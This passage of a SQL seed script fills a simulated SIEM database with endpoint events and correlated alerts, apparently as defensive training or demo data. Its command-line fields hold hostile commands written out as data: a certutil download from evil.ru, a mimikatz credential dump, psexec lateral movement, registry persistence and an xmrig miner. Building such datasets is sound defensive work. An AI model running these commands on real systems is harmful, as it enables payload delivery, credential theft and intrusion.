    (NOW()-interval '3 days 2 hours', 'WS-DEV-02', 'process_start',  'powershell.exe', 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe', 'a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2', 'cmd.exe',         'powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...', 'pham.duc.d', 'high',     '10.10.2.102', NULL, 'allowed', 'Suspicious Encoded PowerShell', 'execution', 'T1059.001'),
    (NOW()-interval '3 days 1 hour',  'WS-DEV-02', 'process_start',  'certutil.exe',   'C:\Windows\System32\certutil.exe',   'b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3', 'powershell.exe',  'certutil -urlcache -split -f http://evil.ru/payload.exe C:\Temp\svc.exe', 'pham.duc.d', 'critical', '10.10.2.102', 'C:\Temp\svc.exe', 'blocked', 'LOLBAS CertUtil Download', 'defense_evasion', 'T1218'),
    (NOW()-interval '3 days 50 min',  'WS-DEV-02', 'file_create',    'powershell.exe', 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe', 'a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2', 'cmd.exe',         'powershell -c Invoke-WebRequest ...', 'pham.duc.d', 'high',     '10.10.2.102', 'C:\Users\pham.duc.d\AppData\Local\Temp\beacon.dll', 'allowed', 'Suspicious DLL Drop', 'persistence', 'T1547'),
    (NOW()-interval '3 days 45 min',  'WS-DEV-02', 'registry_modify','reg.exe',        'C:\Windows\System32\reg.exe',        'c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4', 'powershell.exe',  'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /d beacon.dll', 'pham.duc.d', 'high', '10.10.2.102', NULL, 'allowed', 'Registry Persistence', 'persistence', 'T1547.001'),
    (NOW()-interval '3 days 30 min',  'WS-DEV-02', 'process_start',  'mimikatz.exe',   'C:\Temp\mimikatz.exe',               'd4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5', 'powershell.exe',  'mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords"', 'pham.duc.d', 'critical', '10.10.2.102', NULL, 'blocked', 'Mimikatz Credential Dump', 'credential_access', 'T1003.001'),
    -- Lateral movement tools
    (NOW()-interval '3 days 20 min',  'WS-DEV-02', 'process_start',  'psexec.exe',     'C:\Tools\psexec.exe',                'e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6', 'cmd.exe',         'psexec \\10.0.2.10 -u admin -p *** cmd.exe', 'pham.duc.d', 'critical', '10.10.2.102', NULL, 'allowed', 'PsExec Remote Execution', 'lateral_movement', 'T1570'),
    (NOW()-interval '3 days 15 min',  'DB-PROD-01','process_start',  'cmd.exe',        'C:\Windows\System32\cmd.exe',        'f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1', 'psexesvc.exe',    'cmd.exe /c whoami && net user && net localgroup administrators', 'admin', 'critical', '10.0.2.10', NULL, 'allowed', 'Reconnaissance Commands', 'discovery', 'T1087'),
    (NOW()-interval '3 days 10 min',  'DB-PROD-01','process_start',  'sqlcmd.exe',     'C:\Program Files\Microsoft SQL Server\sqlcmd.exe', 'a2b3c4d5e6f7a2b3c4d5e6f7a2b3c4d5e6f7a2b3c4d5e6f7a2b3c4d5e6f7a2b3', 'cmd.exe', 'sqlcmd -S 127.0.0.1 -Q "SELECT * FROM customers INTO OUTFILE ..."', 'admin', 'critical', '10.0.2.10', 'C:\Temp\dump.csv', 'allowed', 'Database Exfiltration', 'collection', 'T1005');

-- === Cryptominer on workstation ===
INSERT INTO endpoint_events (timestamp, hostname, event_type, process_name, process_path, process_hash, parent_process, command_line, user_name, severity, src_ip, file_path, action_taken, detection_name, mitre_tactic, mitre_technique)
SELECT
    NOW() - interval '1 day' + (s * interval '10 minutes'),
    'WS-FIN-01',
    'process_start',
    'xmrig.exe',
    'C:\Users\hoang.thi.e\AppData\Roaming\WindowsUpdate\xmrig.exe',
    'dead1234beef5678dead1234beef5678dead1234beef5678dead1234beef5678',
    'explorer.exe',
    'xmrig.exe -o stratum+tcp://pool.minexmr.com:4444 -u wallet123',
    'hoang.thi.e',
    'high',
    '10.10.3.101',
    NULL,
    CASE WHEN s < 3 THEN 'allowed' ELSE 'quarantined' END,
    'Cryptominer XMRig',
    'impact',
    'T1496'
FROM generate_series(1, 10) AS s;


-- =====================================================================
-- 7. SIEM ALERTS (Correlation / Detection Rules)
-- =====================================================================
CREATE TABLE alerts (
    alert_id SERIAL PRIMARY KEY,
    timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    alert_name VARCHAR(150) NOT NULL,
    severity VARCHAR(10) NOT NULL,          -- info, low, medium, high, critical
    source VARCHAR(50) NOT NULL,            -- firewall, edr, siem_rule, ids, threat_intel, anomaly_detection
    src_ip VARCHAR(50),
    dst_ip VARCHAR(50),
    user_name VARCHAR(100),
    status VARCHAR(20) NOT NULL,            -- new, in_progress, resolved, false_positive, escalated
    assigned_to VARCHAR(100),
    description TEXT,
    mitre_tactic VARCHAR(50),
    mitre_technique VARCHAR(20),
    event_count INT DEFAULT 1,
    first_seen TIMESTAMP,
    last_seen TIMESTAMP
);

-- Pre-correlated alerts
INSERT INTO alerts (timestamp, alert_name, severity, source, src_ip, dst_ip, user_name, status, assigned_to, description, mitre_tactic, mitre_technique, event_count, first_seen, last_seen) VALUES
    -- Port scan alert
    (NOW()-interval '2 days',          'External Port Scan Detected',                    'high',     'firewall',          '45.33.32.156',   '10.0.3.10',      NULL,          'in_progress', 'nguyen.van.a', 'Sequential port scan from known Shodan IP targeting web server APP-WEB-01. 1024 ports scanned in under 4 minutes.', 'reconnaissance', 'T1046', 1024, NOW()-interval '2 days', NOW()-interval '2 days'),
    -- Brute force alert
    (NOW()-interval '1 day',           'SSH Brute Force — Successful After 294 Failures','critical',  'siem_rule',        '185.220.101.33', '10.0.3.10',      'admin',       'escalated',   'tran.thi.b',   'Brute-force attack against admin account on APP-WEB-01 via SSH. 294 failed attempts followed by successful login from Tor exit node.', 'credential_access', 'T1110.001', 300, NOW()-interval '1 day', NOW()-interval '1 day'),
    -- Data exfiltration alert
    (NOW()-interval '5 days',          'Anomalous Large Outbound Transfer',              'critical',  'anomaly_detection','10.0.2.10',      '185.220.101.33', NULL,          'new',         NULL,           'Database server DB-PROD-01 sent >500MB to known malicious IP in Russia at 03:00 local time. Highly unusual for this asset.', 'exfiltration', 'T1041', 50, NOW()-interval '5 days', NOW()-interval '5 days'),
    -- Lateral movement alert
    (NOW()-interval '3 days',          'Internal Lateral Movement — SMB/RDP Spray',      'high',     'siem_rule',        '10.10.2.102',    NULL,             'pham.duc.d',  'in_progress', 'nguyen.van.a', 'Workstation WS-DEV-02 attempted SMB/RDP connections to 10+ internal hosts within 1 hour including domain controllers and database servers.', 'lateral_movement', 'T1021', 200, NOW()-interval '3 days', NOW()-interval '3 days'),
    -- DNS tunneling alert
    (NOW()-interval '3 days',          'Possible DNS Tunneling Detected',                'high',     'ids',              '10.10.2.102',    NULL,             NULL,          'new',         NULL,           'Host WS-DEV-02 generated 500+ TXT queries to *.evil-tunnel.xyz with encoded subdomain labels. Pattern consistent with DNS exfiltration tool.', 'exfiltration', 'T1071.004', 500, NOW()-interval '3 days', NOW()-interval '3 days'),
    -- DGA alert
    (NOW()-interval '1 day',           'DGA Domain Activity — Possible Malware C2',      'medium',   'threat_intel',     '10.10.3.101',    NULL,             'hoang.thi.e', 'in_progress', 'nguyen.van.a', 'Finance workstation WS-FIN-01 queried 300 algorithmically-generated domains in 2.5 hours. 70% returned NXDOMAIN. Pattern matches known DGA families.', 'command_and_control', 'T1568.002', 300, NOW()-interval '1 day', NOW()-interval '1 day'),
    -- Cryptominer alert
    (NOW()-interval '1 day',           'Cryptominer Detected on Endpoint',               'medium',   'edr',              '10.10.3.101',    '104.18.22.33',   'hoang.thi.e', 'resolved',    'nguyen.van.a', 'XMRig cryptominer detected on WS-FIN-01. Process was quarantined by EDR after 3 executions. Stratum connection to mining pool observed.', 'impact', 'T1496', 10, NOW()-interval '1 day', NOW()-interval '22 hours'),
    -- Impossible travel alert
    (NOW()-interval '6 hours',         'Impossible Travel — CTO Account',                'high',     'anomaly_detection',NULL,              NULL,             'do.quang.g',  'new',         NULL,           'CTO account authenticated from Vietnam (10.10.5.101) and China (103.45.67.89) within 10 minutes. Geographic distance makes physical travel impossible.', 'initial_access', 'T1078', 2, NOW()-interval '6 hours', NOW()-interval '5 hours 50 min'),
    -- Former employee alert
    (NOW()-interval '2 days',          'Disabled Account Active — vo.thi.l',             'critical',  'siem_rule',       '103.45.67.89',   NULL,             'vo.thi.l',    'escalated',   'tran.thi.b',   'Former employee account vo.thi.l (deactivated 60 days ago) logged in 20 times from external IP accessing VPN, AWS Console, SSH, and database services.', 'persistence', 'T1078.004', 20, NOW()-interval '2 days', NOW()-interval '2 days'),
    -- Credential stuffing alert
    (NOW()-interval '4 days',          'Credential Stuffing Attack — Web Application',   'high',     'siem_rule',        '91.108.56.0/24', '10.0.3.10',      NULL,          'resolved',    'dang.van.k',   'Automated login attempts against web application from 91.108.56.x subnet. 500 failures across 8 distinct usernames in 16 minutes.', 'credential_access', 'T1110.004', 500, NOW()-interval '4 days', NOW()-interval '4 days'),
    -- Encoded PowerShell alert
    (NOW()-interval '3 days 2 hours',  'Encoded PowerShell Execution',                  'high',     'edr',              '10.10.2.102',    NULL,             'pham.duc.d',  'in_progress', 'nguyen.van.a', 'Base64-encoded PowerShell command executed on WS-DEV-02. Followed by certutil download attempt, suspicious DLL drop, and registry persistence.', 'execution', 'T1059.001', 4, NOW()-interval '3 days 2 hours', NOW()-interval '3 days 45 min'),
    -- Mimikatz alert
    (NOW()-interval '3 days 30 min',   'Credential Dumping Tool — Mimikatz',            'critical',  'edr',             '10.10.2.102',    NULL,             'pham.duc.d',  'in_progress', 'tran.thi.b',   'Mimikatz execution detected on WS-DEV-02 targeting LSASS for credential extraction. Process was blocked by EDR but indicates active compromise.', 'credential_access', 'T1003.001', 1, NOW()-interval '3 days 30 min', NOW()-interval '3 days 30 min'),
    -- Background noise alerts
    (NOW()-interval '7 days',          'Multiple Failed VPN Logins',                     'low',      'siem_rule',        '113.161.45.22',  '10.0.0.1',       'nguyen.van.a','false_positive','nguyen.van.a','5 failed VPN login attempts from analyst home IP — password expired.', 'credential_access', 'T1110', 5, NOW()-interval '7 days', NOW()-interval '7 days'),
    (NOW()-interval '10 days',         'Unusual Outbound DNS Volume',                    'low',      'anomaly_detection','10.0.3.20',      NULL,             NULL,          'false_positive','dang.van.k','API server increased DNS queries during deployment — new microservices resolving dependencies.', 'command_and_control', 'T1071.004', 2500, NOW()-interval '10 days', NOW()-interval '10 days'),
    (NOW()-interval '14 days',         'RDP Brute Force from Internal Host',             'medium',   'siem_rule',        '10.10.4.101',    '10.0.1.10',      'vu.minh.f',   'resolved',    'nguyen.van.a', 'HR workstation had RDP client misconfigured with wrong credentials for DC-PRIMARY. User confirmed — configuration issue.', 'credential_access', 'T1110.001', 15, NOW()-interval '14 days', NOW()-interval '14 days');

-- === Bulk auto-generated lower-severity alerts ===
INSERT INTO alerts (timestamp, alert_name, severity, source, src_ip, dst_ip, user_name, status, assigned_to, description, mitre_tactic, mitre_technique, event_count, first_seen, last_seen)
SELECT
    NOW() - (random() * interval '30 days'),
    (ARRAY[
        'Outbound Connection to Rare Country',
        'Failed Login Threshold Exceeded',
        'Large File Upload Detected',
        'New Service Installed',
        'Scheduled Task Created',
        'USB Mass Storage Connected',
        'Suspicious User Agent Detected',
        'After-Hours VPN Login',
        'Admin Account Used Interactively',
        'Cleartext Protocol Detected'
    ])[floor(random()*10+1)],
    (ARRAY['low','low','medium','low','info'])[floor(random()*5+1)],
    (ARRAY['siem_rule','firewall','edr','ids','anomaly_detection'])[floor(random()*5+1)],
    '10.' || trunc(random()*200+1)::int || '.' || trunc(random()*5+1)::int || '.' || trunc(random()*200+1)::int,
    CASE WHEN random() > 0.5 THEN trunc(random()*223+1)::int || '.' || trunc(random()*255)::int || '.' || trunc(random()*255)::int || '.' || trunc(random()*255+1)::int ELSE NULL END,
    (ARRAY['nguyen.van.a','le.van.c','pham.duc.d','hoang.thi.e','svc_monitoring','svc_deploy',NULL])[floor(random()*7+1)],
    (ARRAY['new','resolved','false_positive','resolved','resolved'])[floor(random()*5+1)],
    (ARRAY['nguyen.van.a','tran.thi.b','dang.van.k',NULL,NULL])[floor(random()*5+1)],
    'Auto-generated alert from detection rule.',
    (ARRAY['initial_access','execution','persistence','defense_evasion','credential_access','discovery','lateral_movement','collection','exfiltration','command_and_control',NULL])[floor(random()*11+1)],
    (ARRAY['T1078','T1059','T1547','T1070','T1110','T1087','T1021','T1005','T1041','T1071',NULL])[floor(random()*11+1)],
    trunc(random()*50+1)::int,
    NOW() - (random() * interval '30 days'),
    NOW() - (random() * interval '15 days')
FROM generate_series(1, 200);